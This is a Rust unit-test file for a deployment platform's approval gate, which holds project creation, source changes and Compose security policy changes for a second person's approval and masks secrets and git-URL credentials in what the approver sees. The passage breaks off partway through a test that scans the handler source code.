// SPDX-FileCopyrightText: 2024-2026 Temps Contributors
// SPDX-License-Identifier: MIT OR Apache-2.0

use std::sync::{Arc, Mutex};

use axum::body::Bytes;
use axum::http::{Method, StatusCode};
use sea_orm::{DatabaseBackend, MockDatabase};
use temps_auth::{DefaultSensitiveActionAuthorizer, Role};
use temps_core::{
    ChangeApprovalError, ChangeApprovals, ChangeRequestTicket, ChangeRequesterKind,
    NewChangeRequest, SensitiveActionAuthorizer,
};
use temps_entities::approval_settings;
use temps_entities::compose_security::ComposeSecurityCheck;
use temps_presets::stored_preset::StoredPresetConfigExt as _;

use super::*;

const PROJECT: i32 = 5;

/// Approval requests kept in memory.
#[derive(Default)]
struct Recorded(Mutex<Vec<NewChangeRequest>>);

impl Recorded {
    fn all(&self) -> Vec<NewChangeRequest> {
        self.0.lock().unwrap().clone()
    }
}

#[async_trait::async_trait]
impl ChangeApprovals for Recorded {
    async fn request_approval(
        &self,
        request: NewChangeRequest,
    ) -> Result<ChangeRequestTicket, ChangeApprovalError> {
        let mut recorded = self.0.lock().unwrap();
        recorded.push(request.clone());
        Ok(ChangeRequestTicket {
            id: recorded.len() as i32,
            action: request.action.to_string(),
            summary: request.summary,
            expires_at: chrono::Utc::now() + chrono::Duration::hours(24),
        })
    }
}

fn settings_row(enabled: bool) -> approval_settings::Model {
    let now = chrono::Utc::now();
    approval_settings::Model {
        id: approval_settings::SETTINGS_ROW_ID,
        enabled,
        approver_mfa_min_age_hours: 24,
        request_ttl_hours: 24,
        updated_by: None,
        created_at: now,
        updated_at: now,
    }
}

/// The gate over the authorizer every installation runs by default, with
/// the instance setting stored as `enabled` for each of the `asks` times the
/// policy is consulted. `None` stores nothing, which is how a fresh install
/// looks.
///
/// The mock database answers the settings read and nothing else: an
/// authorizer that went on to read a session, to challenge for a second
/// factor, would fail the test with a database error.
fn default_gate(enabled: Option<bool>, asks: usize) -> (ApprovalGate, Arc<Recorded>) {
    let mut db = MockDatabase::new(DatabaseBackend::Postgres);
    for _ in 0..asks {
        db = db.append_query_results([enabled.map(settings_row).into_iter().collect::<Vec<_>>()]);
    }
    gate_over(db)
}

fn gate_over(db: MockDatabase) -> (ApprovalGate, Arc<Recorded>) {
    let authorizer: Arc<dyn SensitiveActionAuthorizer> = Arc::new(
        DefaultSensitiveActionAuthorizer::new(Arc::new(db.into_connection())),
    );
    let recorded = Arc::new(Recorded::default());
    (
        ApprovalGate::new(
            authorizer,
            recorded.clone(),
            Arc::new(temps_core::NoopAuditLogger),
        ),
        recorded,
    )
}

fn user(mfa_enabled: bool) -> temps_entities::users::Model {
    let now = chrono::Utc::now();
    temps_entities::users::Model {
        id: 7,
        name: "Test User".to_string(),
        email: "user@example.com".to_string(),
        password_hash: None,
        email_verified: true,
        email_verification_token: None,
        email_verification_expires: None,
        password_reset_token: None,
        password_reset_expires: None,
        must_change_password: false,
        deleted_at: None,
        mfa_secret: None,
        mfa_enabled,
        mfa_recovery_codes: None,
        oidc_subject: None,
        oidc_provider_id: None,
        created_at: now,
        updated_at: now,
    }
}

/// Every kind of caller that can reach these handlers.
fn callers() -> Vec<(&'static str, AuthContext, ChangeRequesterKind)> {
    vec![
        (
            "a session without a second factor",
            AuthContext::new_persisted_session(user(false), Role::Admin, 11),
            ChangeRequesterKind::UserSession,
        ),
        (
            "a session with a second factor that has not stepped up",
            AuthContext::new_persisted_session(user(true), Role::Admin, 11),
            ChangeRequesterKind::UserSession,
        ),
        (
            "an API key",
            AuthContext::new_api_key(user(false), Some(Role::Admin), None, "ci".to_string(), 3),
            ChangeRequesterKind::ApiKey,
        ),
        (
            "a CLI token",
            AuthContext::new_cli_token(user(false), Role::Admin),
            ChangeRequesterKind::CliToken,
        ),
        (
            "a session the server holds no row for",
            AuthContext::new_session(user(false), Role::Admin),
            ChangeRequesterKind::Unattended,
        ),
    ]
}

fn metadata() -> RequestMetadata {
    RequestMetadata {
        ip_address: "127.0.0.1".to_string(),
        user_agent: "approval-gate-test".to_string(),
        headers: axum::http::HeaderMap::new(),
        visitor_id_cookie: None,
        session_id_cookie: None,
        base_url: "https://cp.example.test".to_string(),
        scheme: "https".to_string(),
        host: "cp.example.test".to_string(),
        is_secure: true,
    }
}

fn held(method: Method, uri: &str, body: &'static str) -> ReplayableRequest {
    ReplayableRequest {
        method,
        uri: uri.to_string(),
        body: Bytes::from_static(body.as_bytes()),
    }
}

fn call<'a>(
    gate: &'a ApprovalGate,
    auth: &'a AuthContext,
    metadata: &'a RequestMetadata,
    held: ReplayableRequest,
) -> GateCall<'a> {
    GateCall {
        gate,
        auth,
        metadata,
        approved: None,
        held,
    }
}

fn policy(disabled: &[ComposeSecurityCheck]) -> ComposeSecurityPolicy {
    ComposeSecurityPolicy {
        disabled_checks: disabled.iter().copied().collect(),
    }
}

fn new_project() -> CreateProjectRequest {
    serde_json::from_value(serde_json::json!({
        "name": "shop",
        "repo_owner": "example-owner",
        "repo_name": "example-repository",
        "main_branch": "main",
        "preset": "nextjs",
        "automatic_deploy": true,
        "environment_variables": [
            { "key": "PAYMENT_TOKEN", "value": "s3cret-value", "is_secret": true }
        ],
        "storage_service_ids": [12],
    }))
    .expect("a valid create request")
}

fn from_template() -> crate::handlers::templates::CreateProjectFromTemplateRequest {
    serde_json::from_value(serde_json::json!({
        "template_slug": "example-starter",
        "project_name": "shop",
        "repository_name": "shop",
        "repository_owner": "example-owner",
        "git_provider_connection_id": 4,
        "environment_variables": [
            { "name": "PAYMENT_TOKEN", "value": "s3cret-value", "is_secret": true }
        ],
    }))
    .expect("a valid template request")
}

fn git_source(branch: &str) -> ProjectSource {
    ProjectSource {
        source_type: SourceType::Git,
        git_provider_connection_id: Some(4),
        git_url: None,
        is_public_repo: false,
        repo_owner: "example-owner".to_string(),
        repo_name: "example-repository".to_string(),
        branch: branch.to_string(),
    }
}

fn project(source: ProjectSource, state: &str) -> CurrentProject {
    CurrentProject {
        name: "shop".to_string(),
        slug: "shop".to_string(),
        source,
        state: state.to_string(),
        build: None,
        holds_docker_socket: false,
    }
}

/// The project row the pipeline and build tests read.
fn project_row() -> temps_entities::projects::Model {
    use temps_entities::preset::{Preset, PresetConfig};
    let config = serde_json::json!({ "buildCommand": "npm run build --token=tok-example" });
    serde_json::from_value::<temps_entities::projects::Model>(serde_json::json!({
        "id": PROJECT, "name": "shop", "slug": "shop",
        "repo_name": "example-repository", "repo_owner": "example-owner", "directory": "apps/web",
        "main_branch": "main", "preset": "nixpacks", "pull_only_root_directory": false,
        "created_at": chrono::Utc::now(), "updated_at": chrono::Utc::now(),
        "is_deleted": false, "is_public_repo": false, "attack_mode": false, "shield_mode": "log",
        "ai_write_actions_enabled": false,
        "error_source_context_enabled": false, "vulnerability_scanning_enabled": false,
        "enable_preview_environments": false, "preview_envs_on_demand": false,
        "preview_envs_idle_timeout_seconds": 300, "preview_envs_wake_timeout_seconds": 30,
        "source_type": SourceType::Git, "project_type": temps_entities::types::ProjectType::Server,
        "cross_project_trace_sharing": true, "cloud_telemetry_fidelity": "metered",
        "cloud_telemetry_attribute_allowlist": [], "cloud_telemetry_write_mode": "local",
        "cloud_analytics_write_mode": "local", "hosting": "hosted"
    }))
    .map(|row| temps_entities::projects::Model {
        preset: Preset::Vite,
        preset_config: PresetConfig::parse_for_preset(&Preset::Vite, &config).ok(),
        ..row
    })
    .expect("a valid project row")
}

fn stored_project(row: temps_entities::projects::Model) -> crate::services::types::Project {
    crate::services::ProjectService::map_db_project_to_project(row)
}

fn code(problem: &Problem) -> Option<&str> {
    problem
        .body
        .get("error_code")
        .and_then(|code| code.as_str())
}

// -- the setting off: every gated action behaves as it did --------------------

#[tokio::test]
async fn with_approvals_off_the_compose_policy_change_is_let_through_for_every_caller() {
    for stored in [None, Some(false)] {
        for (who, auth, _) in callers() {
            // A credential without a person also needs
            // `require_mfa_for_sensitive_actions` off, which a fresh install
            // has: it stores no settings.
            let (gate, recorded) = gate_over(
                MockDatabase::new(DatabaseBackend::Postgres)
                    .append_query_results([stored
                        .map(settings_row)
                        .into_iter()
                        .collect::<Vec<_>>()])
                    .append_query_results([Vec::<temps_entities::settings::Model>::new()]),
            );
            let _: temps_core::Clearance = compose_security_policy(
                call(
                    &gate,
                    &auth,
                    &metadata(),
                    held(Method::PUT, "/api/projects/5/compose-security", "{}"),
                ),
                PROJECT,
                &policy(&[]),
            )
            .await
            .unwrap_or_else(|problem| panic!("{who} was stopped: {problem:?}"));
            assert!(recorded.all().is_empty(), "{who}");
        }
    }
}

#[tokio::test]
async fn with_approvals_off_creating_a_project_is_let_through_for_every_caller() {
    for stored in [None, Some(false)] {
        for (who, auth, _) in callers() {
            let (gate, recorded) = default_gate(stored, 2);
            let _: temps_core::Clearance = create_project(
                call(
                    &gate,
                    &auth,
                    &metadata(),
                    held(Method::POST, "/api/projects", "{}"),
                ),
                &new_project(),
                false,
            )
            .await
            .unwrap_or_else(|problem| panic!("{who} was stopped: {problem:?}"));
            let _: temps_core::Clearance = create_project_from_template(
                call(
                    &gate,
                    &auth,
                    &metadata(),
                    held(Method::POST, "/api/projects/from-template", "{}"),
                ),
                &from_template(),
                false,
            )
            .await
            .unwrap_or_else(|problem| panic!("{who} was stopped: {problem:?}"));
            assert!(recorded.all().is_empty(), "{who}");
        }
    }
}

#[tokio::test]
async fn with_approvals_off_a_change_of_source_is_let_through_without_reading_the_project() {
    for stored in [None, Some(false)] {
        for (who, auth, _) in callers() {
            let (gate, recorded) = default_gate(stored, 1);
            let checked = change_project_source(
                call(
                    &gate,
                    &auth,
                    &metadata(),
                    held(Method::POST, "/api/projects/5/git", "{}"),
                ),
                PROJECT,
                || async {
                    panic!("with approvals off the handler makes no extra read")
                        as Result<CurrentProject, Problem>
                },
                |_| panic!("with approvals off the sources are not compared"),
            )
            .await
            .unwrap_or_else(|problem| panic!("{who} was stopped: {problem:?}"));
            // Nothing was read, so the write compares nothing.
            assert_eq!(checked, SourceCheck::ApprovalsOff, "{who}");
            assert!(recorded.all().is_empty(), "{who}");
        }
    }
}

// -- the setting on: the change waits for a second person ---------------------

#[tokio::test]
async fn with_approvals_on_a_compose_policy_change_is_held_for_every_caller() {
    for (who, auth, kind) in callers() {
        let (gate, recorded) = default_gate(Some(true), 1);
        let request = held(
            Method::PUT,
            "/api/projects/5/compose-security",
            r#"{"policy":{"disabled_checks":[]}}"#,
        );

        let problem = compose_security_policy(
            call(&gate, &auth, &metadata(), request.clone()),
            PROJECT,
            &policy(&[
                ComposeSecurityCheck::Privileged,
                ComposeSecurityCheck::DockerSocket,
            ]),
        )
        .await
        .expect_err(who);

        assert_eq!(problem.status_code, StatusCode::FORBIDDEN, "{who}");
        assert_eq!(code(&problem), Some("APPROVAL_REQUIRED"), "{who}");
        let recorded = recorded.all();
        assert_eq!(recorded.len(), 1, "{who}");
        assert_eq!(recorded[0].action, "update_compose_security_policy");
        assert_eq!(recorded[0].requester.kind, kind, "{who}");
        assert_eq!(recorded[0].project_id, Some(PROJECT));
        assert_eq!(recorded[0].required_permission, "projects:write");
        assert_eq!(
            recorded[0].summary,
            "Changing the Compose security policy of project 5"
        );
        assert_eq!(recorded[0].details[0].label, "Checks turned off");
        assert_eq!(recorded[0].details[0].value, "privileged, docker_socket");
        assert_eq!(recorded[0].request, request);
    }
}

#[tokio::test]
async fn a_policy_that_enforces_every_check_says_so() {
    let (gate, recorded) = default_gate(Some(true), 1);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);

    compose_security_policy(
        call(
            &gate,
            &auth,
            &metadata(),
            held(Method::PUT, "/api/projects/5/compose-security", "{}"),
        ),
        PROJECT,
        &policy(&[]),
    )
    .await
    .expect_err("held");

    assert_eq!(
        recorded.all()[0].details[0].value,
        "None: every check is enforced"
    );
}

#[tokio::test]
async fn with_approvals_on_creating_a_project_is_held_and_described_without_secret_values() {
    let (gate, recorded) = default_gate(Some(true), 1);
    let auth = AuthContext::new_persisted_session(user(false), Role::Admin, 11);
    let request = held(Method::POST, "/api/projects", r#"{"name":"shop"}"#);

    let problem = create_project(
        call(&gate, &auth, &metadata(), request.clone()),
        &new_project(),
        false,
    )
    .await
    .expect_err("held");

    assert_eq!(code(&problem), Some("APPROVAL_REQUIRED"));
    assert_eq!(problem.body["action"], "create_project");
    let recorded = recorded.all();
    let request_row = &recorded[0];
    assert_eq!(request_row.action, "create_project");
    assert_eq!(request_row.project_id, None);
    assert_eq!(request_row.required_permission, "projects:create");
    assert_eq!(request_row.summary, "Creating project 'shop'");
    assert_eq!(request_row.request, request);
    let details: Vec<(&str, &str)> = request_row
        .details
        .iter()
        .map(|detail| (detail.label.as_str(), detail.value.as_str()))
        .collect();
    assert!(details.contains(&("Name", "shop")), "{details:?}");
    assert!(
        details.contains(&("Repository", "example-owner/example-repository")),
        "{details:?}"
    );
    assert!(details.contains(&("Branch", "main")), "{details:?}");
    assert!(
        details.contains(&("Git connection", "(none)")),
        "{details:?}"
    );
    assert!(details.contains(&("Deploys on push", "Yes")), "{details:?}");
    assert!(
        details.contains(&("Environment variables", "1 (values not shown)")),
        "{details:?}"
    );
    assert!(
        details.contains(&("Existing services linked", "12")),
        "{details:?}"
    );
    // What the approver reads names the variables' count, never a value.
    let shown = format!("{} {details:?}", request_row.summary);
    assert!(!shown.contains("s3cret-value"));
    assert!(!shown.contains("PAYMENT_TOKEN"));
}

#[tokio::test]
async fn with_approvals_on_creating_from_a_template_is_held() {
    let (gate, recorded) = default_gate(Some(true), 1);
    let auth = AuthContext::new_api_key(user(false), Some(Role::Admin), None, "ci".to_string(), 3);

    let problem = create_project_from_template(
        call(
            &gate,
            &auth,
            &metadata(),
            held(Method::POST, "/api/projects/from-template", "{}"),
        ),
        &from_template(),
        false,
    )
    .await
    .expect_err("held");

    assert_eq!(code(&problem), Some("APPROVAL_REQUIRED"));
    let recorded = recorded.all();
    assert_eq!(recorded[0].action, "create_project");
    assert_eq!(recorded[0].requester.kind, ChangeRequesterKind::ApiKey);
    assert_eq!(recorded[0].requester.credential_id, Some(3));
    assert_eq!(
        recorded[0].summary,
        "Creating project 'shop' from template 'example-starter'"
    );
    let shown = format!("{:?}", recorded[0].details);
    assert!(shown.contains("example-owner/shop"), "{shown}");
    assert!(shown.contains("Git connection"), "{shown}");
    assert!(shown.contains("#4"), "{shown}");
    assert!(shown.contains("1 (values not shown)"), "{shown}");
    assert!(!shown.contains("s3cret-value"));
}

#[tokio::test]
async fn with_approvals_on_a_change_of_source_is_held_showing_what_changes() {
    // Asked twice: once to see whether the project has to be read, once to
    // decide.
    let (gate, recorded) = default_gate(Some(true), 2);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    let request = held(
        Method::POST,
        "/api/projects/5/git",
        r#"{"main_branch":"release"}"#,
    );

    let problem = change_project_source(
        call(&gate, &auth, &metadata(), request.clone()),
        PROJECT,
        || async { Ok(project(git_source("main"), "v1")) },
        |current| ProjectSource {
            branch: "release".to_string(),
            repo_name: "another-repository".to_string(),
            ..current.clone()
        },
    )
    .await
    .expect_err("held");

    assert_eq!(code(&problem), Some("APPROVAL_REQUIRED"));
    assert_eq!(problem.body["action"], "change_project_source");
    let recorded = recorded.all();
    assert_eq!(recorded.len(), 1);
    assert_eq!(recorded[0].action, "change_project_source");
    assert_eq!(recorded[0].project_id, Some(PROJECT));
    assert_eq!(recorded[0].required_permission, "projects:write");
    assert_eq!(recorded[0].summary, "Changing the source of project 'shop'");
    assert_eq!(recorded[0].request, request);
    assert_eq!(recorded[0].precondition.as_deref(), Some("v1"));
    let details: Vec<(&str, &str)> = recorded[0]
        .details
        .iter()
        .map(|detail| (detail.label.as_str(), detail.value.as_str()))
        .collect();
    assert_eq!(
        details,
        vec![
            ("Source", "git (now git)"),
            (
                "Repository",
                "example-owner/another-repository (now example-owner/example-repository)"
            ),
            ("Branch", "release (now main)"),
            ("Git connection", "#4 (now #4)"),
        ]
    );
}

/// The details of the request `change_project_source` records for `wanted`.
async fn source_change_details(
    current: ProjectSource,
    wanted: ProjectSource,
) -> Vec<(String, String)> {
    let (gate, recorded) = default_gate(Some(true), 2);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    let request = held(Method::POST, "/api/projects/5/git", r#"{}"#);
    let problem = change_project_source(
        call(&gate, &auth, &metadata(), request),
        PROJECT,
        || async { Ok(project(current, "v1")) },
        |_| wanted,
    )
    .await
    .expect_err("held");
    assert_eq!(code(&problem), Some("APPROVAL_REQUIRED"));
    recorded.all()[0]
        .details
        .iter()
        .map(|detail| (detail.label.clone(), detail.value.clone()))
        .collect()
}

#[tokio::test]
async fn a_change_of_the_git_connection_alone_shows_both_connections() {
    let details = source_change_details(
        git_source("main"),
        ProjectSource {
            git_provider_connection_id: Some(9),
            ..git_source("main")
        },
    )
    .await;
    assert!(
        details.contains(&("Git connection".to_string(), "#9 (now #4)".to_string())),
        "{details:?}"
    );
    let removed = source_change_details(
        git_source("main"),
        ProjectSource {
            git_provider_connection_id: None,
            ..git_source("main")
        },
    )
    .await;
    assert!(
        removed.contains(&("Git connection".to_string(), "(none) (now #4)".to_string())),
        "{removed:?}"
    );
}

/// A connected project is cloned by owner and name even when it also stores a
/// URL, which the console saves for it.
#[tokio::test]
async fn the_approver_sees_the_repository_that_is_cloned() {
    let connected = ProjectSource {
        git_url: Some("https://git.example.test/example-owner/example-repository.git".to_string()),
        ..git_source("main")
    };
    let moved = ProjectSource {
        repo_name: "another-repository".to_string(),
        ..connected.clone()
    };
    let details = source_change_details(connected.clone(), moved.clone()).await;
    assert!(
        details.contains(&(
            "Repository".to_string(),
            "example-owner/another-repository (now example-owner/example-repository)".to_string()
        )),
        "{details:?}"
    );

    // Its URL still names the first repository, so cloning by URL again is
    // another change of what runs.
    let switched = ProjectSource {
        is_public_repo: true,
        ..moved.clone()
    };
    let details = source_change_details(moved.clone(), switched).await;
    for expected in [
        (
            "Repository",
            "https://git.example.test/example-owner/example-repository.git \
             (now example-owner/another-repository)",
        ),
        ("Cloned from", "its public URL (now the Git connection)"),
    ] {
        let expected = (expected.0.to_string(), expected.1.to_string());
        assert!(details.contains(&expected), "{details:?}");
    }

    // A URL that is not cloned yet is named as well.
    let with_url = ProjectSource {
        git_url: Some("https://git.example.test/example-owner/fork.git".to_string()),
        ..moved.clone()
    };
    let details = source_change_details(moved, with_url).await;
    assert!(
        details.contains(&(
            "Repository URL".to_string(),
            "https://git.example.test/example-owner/fork.git (now \
             https://git.example.test/example-owner/example-repository.git)"
                .to_string()
        )),
        "{details:?}"
    );
}

#[test]
fn git_settings_say_which_repository_is_cloned() {
    let current = git_source("main");
    let save = |body: serde_json::Value| {
        let settings = serde_json::from_value(body).expect("a valid Git settings request");
        git_settings_source(&settings, &current)
    };
    let body = serde_json::json!({
        "git_provider_connection_id": 4, "repo_owner": "example-owner",
        "repo_name": "example-repository", "main_branch": "main", "directory": "/",
    });
    assert_eq!(save(body.clone()), current);
    let mut public = body;
    public["is_public_repo"] = true.into();
    assert_eq!(
        save(public),
        ProjectSource {
            is_public_repo: true,
            ..current.clone()
        }
    );
}

#[tokio::test]
async fn credentials_in_a_git_url_never_reach_the_approval_details() {
    let current = ProjectSource {
        git_url: Some("https://old-user:old-secret@git.example.test/team/app.git".to_string()),
        is_public_repo: true,
        ..git_source("main")
    };
    let wanted = ProjectSource {
        git_url: Some(
            "https://ghp_exampletoken@git.example.test/team/app.git?private_token=tok-example#frag"
                .to_string(),
        ),
        is_public_repo: true,
        ..git_source("main")
    };
    let details = source_change_details(current, wanted).await;
    let shown = format!("{details:?}");
    for secret in [
        "old-user",
        "old-secret",
        "ghp_exampletoken",
        "tok-example",
        "frag",
    ] {
        assert!(!shown.contains(secret), "{secret} shown in {shown}");
    }
    assert!(
        details.contains(&(
            "Repository".to_string(),
            "https://***@git.example.test/team/app.git?*** \
             (now https://***:***@git.example.test/team/app.git)"
                .to_string()
        )),
        "{details:?}"
    );

    let not_a_url = source_change_details(
        git_source("main"),
        ProjectSource {
            git_url: Some("deploy-token:s3cret@git.example.test:team/app.git".to_string()),
            ..git_source("main")
        },
    )
    .await;
    assert!(
        !format!("{not_a_url:?}").contains("s3cret"),
        "{not_a_url:?}"
    );
}

#[tokio::test]
async fn creating_a_project_from_a_git_url_with_credentials_does_not_show_them() {
    let (gate, recorded) = default_gate(Some(true), 1);
    let auth = AuthContext::new_persisted_session(user(false), Role::Admin, 11);
    let mut project = new_project();
    project.git_url = Some("https://user:s3cret-pass@git.example.test/team/app.git".to_string());
    project.is_public_repo = Some(true);
    project.git_provider_connection_id = Some(7);

    create_project(
        call(
            &gate,
            &auth,
            &metadata(),
            held(Method::POST, "/api/projects", "{}"),
        ),
        &project,
        false,
    )
    .await
    .expect_err("held");

    let recorded = recorded.all();
    let details: Vec<(&str, &str)> = recorded[0]
        .details
        .iter()
        .map(|detail| (detail.label.as_str(), detail.value.as_str()))
        .collect();
    assert!(
        !format!("{details:?}").contains("s3cret-pass"),
        "{details:?}"
    );
    assert!(
        details.contains(&(
            "Repository",
            "https://***:***@git.example.test/team/app.git"
        )),
        "{details:?}"
    );
    assert!(details.contains(&("Git connection", "#7")), "{details:?}");
}

#[tokio::test]
async fn with_approvals_on_an_update_that_leaves_the_source_alone_is_not_held() {
    // A full project update or a settings save sends the repository and the
    // branch whether or not they change.
    let (gate, recorded) = default_gate(Some(true), 1);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);

    let checked = change_project_source(
        call(
            &gate,
            &auth,
            &metadata(),
            held(Method::PUT, "/api/projects/5", "{}"),
        ),
        PROJECT,
        || async { Ok(project(git_source("main"), "v1")) },
        Clone::clone,
    )
    .await
    .expect("nothing about the source changes");

    assert!(recorded.all().is_empty());
    // Let through as "no change" against this source: the write refuses if
    // the project no longer has it once it holds the row lock.
    assert_eq!(
        checked,
        SourceCheck::Against(crate::services::CheckedSource {
            source_type: SourceType::Git,
            git_provider_connection_id: Some(4),
            git_url: None,
            is_public_repo: false,
            repo_owner: "example-owner".to_string(),
            repo_name: "example-repository".to_string(),
            main_branch: "main".to_string(),
            build_state: None,
            held_state: None,
            approved: None,
        })
    );
}

fn settings_save(body: serde_json::Value) -> UpdateProjectSettingsRequest {
    serde_json::from_value(body).expect("a valid settings request")
}

#[test]
fn a_settings_save_is_checked_against_the_source_when_it_can_change_what_runs() {
    use serde_json::json;
    for (body, approved, checked) in [
        // The preview toggle decides what a branch push runs.
        (json!({"enable_preview_environments": true}), false, true),
        (json!({"enable_preview_environments": false}), false, true),
        (json!({"main_branch": "main"}), false, true),
        (json!({"repo_owner": "example-owner"}), false, true),
        (json!({"repo_name": "example-repository"}), false, true),
        (json!({"git_provider_connection_id": 4}), false, true),
        // So does how the code is built.
        (json!({"directory": "apps/web"}), false, true),
        (json!({"preset": "vite"}), false, true),
        (
            json!({"preset_config": {"buildCommand": "make"}}),
            false,
            true,
        ),
        (json!({"image_retention_hours": 48}), true, true),
        // Settings outside the source stay last-writer-wins, unread.
        (json!({"image_retention_hours": 48}), false, false),
        (
            json!({"preview_envs_idle_timeout_seconds": 600, "attack_mode": true}),
            false,
            false,
        ),
        (json!({}), false, false),
    ] {
        assert_eq!(
            settings_save_checks_source(&settings_save(body.clone()), approved),
            checked,
            "{body} (approved: {approved})"
        );
    }
}

#[tokio::test]
async fn with_approvals_on_a_preview_toggle_save_is_not_held_and_carries_the_source_it_read() {
    // Nothing about the source changes, so nobody is asked; the save hands
    // the source it read to the write, which refuses with
    // `PROJECT_SOURCE_CHANGED` if another change landed before it holds the
    // row lock, instead of turning previews on for a source nobody saw.
    let settings = settings_save(serde_json::json!({"enable_preview_environments": true}));
    assert!(settings_save_checks_source(&settings, false));
    let (gate, recorded) = default_gate(Some(true), 1);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);

    let checked = change_project_source(
        call(
            &gate,
            &auth,
            &metadata(),
            held(
                Method::POST,
                "/api/projects/5/settings",
                r#"{"enable_preview_environments":true}"#,
            ),
        ),
        PROJECT,
        || async { Ok(project(git_source("main"), "v1")) },
        |current| settings_save_source(&settings, current),
    )
    .await
    .expect("a preview toggle changes no source");

    assert!(recorded.all().is_empty());
    assert_eq!(
        checked,
        SourceCheck::Against(crate::services::CheckedSource::from(&git_source("main")))
    );
}

#[test]
fn a_settings_save_leaves_the_source_it_names_and_keeps_the_rest() {
    let current = git_source("main");
    assert_eq!(
        settings_save_source(
            &settings_save(serde_json::json!({"enable_preview_environments": true})),
            &current
        ),
        current
    );
    assert_eq!(
        settings_save_source(
            &settings_save(serde_json::json!({
                "main_branch": "release",
                "repo_name": "other-repository",
                // Zero or less removes the connection.
                "git_provider_connection_id": 0,
            })),
            &current
        ),
        ProjectSource {
            git_provider_connection_id: None,
            repo_name: "other-repository".to_string(),
            branch: "release".to_string(),
            ..current.clone()
        }
    );
}

#[tokio::test]
async fn each_part_of_the_source_counts_as_a_change() {
    let current = git_source("main");
    let changes: Vec<(&str, ProjectSource)> = vec![
        (
            "the kind of source",
            ProjectSource {
                source_type: SourceType::DockerImage,
                ..current.clone()
            },
        ),
        (
            "the connection the repository is read through",
            ProjectSource {
                git_provider_connection_id: Some(9),
                ..current.clone()
            },
        ),
        (
            "the repository URL",
            ProjectSource {
                git_url: Some("https://git.example.test/example-owner/other.git".to_string()),
                ..current.clone()
            },
        ),
        (
            "which of its two repositories is cloned",
            ProjectSource {
                is_public_repo: true,
                ..current.clone()
            },
        ),
        (
            "the repository owner",
            ProjectSource {
                repo_owner: "another-owner".to_string(),
                ..current.clone()
            },
        ),
        (
            "the repository name",
            ProjectSource {
                repo_name: "another-repository".to_string(),
                ..current.clone()
            },
        ),
        (
            "the branch",
            ProjectSource {
                branch: "release".to_string(),
                ..current.clone()
            },
        ),
    ];
    for (what, wanted) in changes {
        let (gate, recorded) = default_gate(Some(true), 2);
        let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
        let source = current.clone();

        let result = change_project_source(
            call(
                &gate,
                &auth,
                &metadata(),
                held(Method::PUT, "/api/projects/5", "{}"),
            ),
            PROJECT,
            || async { Ok(project(source, "v1")) },
            |_| wanted,
        )
        .await;

        assert!(result.is_err(), "changing {what} was not held");
        assert_eq!(recorded.all().len(), 1, "{what}");
    }
}

#[tokio::test]
async fn a_project_that_cannot_be_read_stops_the_change() {
    let (gate, recorded) = default_gate(Some(true), 1);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);

    let problem = change_project_source(
        call(
            &gate,
            &auth,
            &metadata(),
            held(Method::POST, "/api/projects/5/git", "{}"),
        ),
        PROJECT,
        || async {
            Err(temps_core::error_builder::not_found()
                .title("Project Not Found")
                .detail("project 5 not found")
                .build())
        },
        Clone::clone,
    )
    .await
    .expect_err("the project is gone");

    assert_eq!(problem.status_code, StatusCode::NOT_FOUND);
    assert!(recorded.all().is_empty());
}

#[tokio::test]
async fn an_approved_change_of_source_runs_once_even_if_the_source_already_matches() {
    // The approver runs what was approved. Whether the project has moved
    // since is the service's business; the gate does not skip its claim.
    let (gate, recorded) = default_gate(Some(true), 0);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    let approved = ApprovedChange::new(1, "change_project_source".to_string());

    change_project_source(
        GateCall {
            gate: &gate,
            auth: &auth,
            metadata: &metadata(),
            approved: Some(&approved),
            held: held(Method::POST, "/api/projects/5/git", "{}"),
        },
        PROJECT,
        || async { Ok(project(git_source("main"), "v1")) },
        Clone::clone,
    )
    .await
    .expect("the approval opens the gate");

    assert!(approved.was_claimed());
    assert!(recorded.all().is_empty());
}

#[tokio::test]
async fn an_approval_for_one_project_action_does_not_open_another() {
    let (gate, _) = default_gate(Some(true), 0);
    let auth = AuthContext::new_persisted_session(user(true), Role::Admin, 11);
    let approved = ApprovedChange::new(1, "create_project".to_string());

    let problem = compose_security_policy(
        GateCall {
            gate: &gate,
            auth: &auth,
            metadata: &metadata(),
            approved: Some(&approved),
            held: held(Method::PUT, "/api/projects/5/compose-security", "{}"),
        },
        PROJECT,
        &policy(&[]),
    )
    .await
    .expect_err("an approval to create a project does not change a policy");

    assert_eq!(problem.status_code, StatusCode::CONFLICT);
    assert_eq!(code(&problem), Some("APPROVED_CHANGE_MISMATCH"));
    assert!(!approved.was_claimed());
}

// -- the handlers ask before they change anything -----------------------------

/// Each gated handler calls its gate after its permission checks and before
/// the service call that makes the change. A source scan, like the other
/// handler-order checks in this file's neighbours: the handlers need a
/// database and a container runtime to run.
#[test]
fn every_gated_handler_asks_after_its_guards_and_before_it_writes() {
    let handlers = include_str!("../handlers.rs");
    let compose = include_str!("../compose_security.rs");
    for (source, handler, guard, gate, write) in [
        (
            compose,
            "pub async fn update_compose_security(",
            "require_policy_admin(&auth)?;",
            "approval_gates::compose_security_policy(",
            ".compose_security_service\n        .update(",
        ),
        (
            handlers,
            "pub async fn create_project(",
            "require_project_creation_permissions(&auth, &project, ai_call.is_some())?;",
            "approval_gates::create_project(",
            ".create_project_with_services_as(",
        ),
        (
            handlers,
            "pub async fn create_project_from_template(",
            "require_template_creation_permissions(&auth)?;",
            "approval_gates::create_project_from_template(",
            ".preflight_guard_reserved_slug(",
        ),
        (
            handlers,
            "pub async fn update_project(",
            "project_scope_guard!(auth, id);",
            "approval_gates::change_project_source(",
            ".update_project_with_build_settings_checked(",
        ),
        (
            handlers,
            "pub async fn change_project_source(",
            "project_access_guard!(auth, id, state.project_access_checker);",
            "approval_gates::change_project_source(",
            ".set_source_type_checked(",
        ),
        (
            handlers,
            "pub async fn update_project_settings(",
            "project_access_guard!(auth, project_id, state.project_access_checker);",
            "approval_gates::change_project_source(",
            ".update_project_settings_as(",
        ),
        (
            handlers,
            "pub async fn trigger_project_pipeline(",
            "project_permission_guard!(auth, DeploymentsCreate, id, state.project_access_checker);",
